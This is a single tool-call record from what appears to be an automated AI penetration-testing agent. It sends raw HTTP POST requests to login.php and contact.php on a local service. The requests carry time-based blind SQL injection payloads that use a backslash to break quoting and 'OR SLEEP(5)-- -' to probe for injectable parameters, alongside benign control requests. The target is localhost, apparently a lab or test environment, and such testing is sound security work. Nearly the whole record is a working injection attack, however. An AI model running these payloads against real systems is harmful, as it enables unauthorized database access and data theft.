# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用反斜杠破坏引号配对 + SLEEP 做时间盲注对照, 判定 login/contact 是否存在真实注入点","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":200,"max-requests":6,"packet":"{{params(req)}}","timeout":25,"variables":{"req":["POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 44\r\nConnection: close\r\n\r\nusername=admin\\\u0026password=%20OR%20SLEEP(5)--%20-","POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\nConnection: close\r\n\r\nusername=\\\u0026password=%20OR%20SLEEP(5)--%20-","POST /contact.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 56\r\nConnection: close\r\n\r\nname=a\\\u0026email=a@b.com\u0026message=%20OR%20SLEEP(5)--%20-","POST /contact.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\nConnection: close\r\n\r\nname=a\u0026email=a@b.com\u0026message=plain","POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: close\r\n\r\nusername=admin\u0026password=x"]}},"identifier":"backslash_time_based"}
```

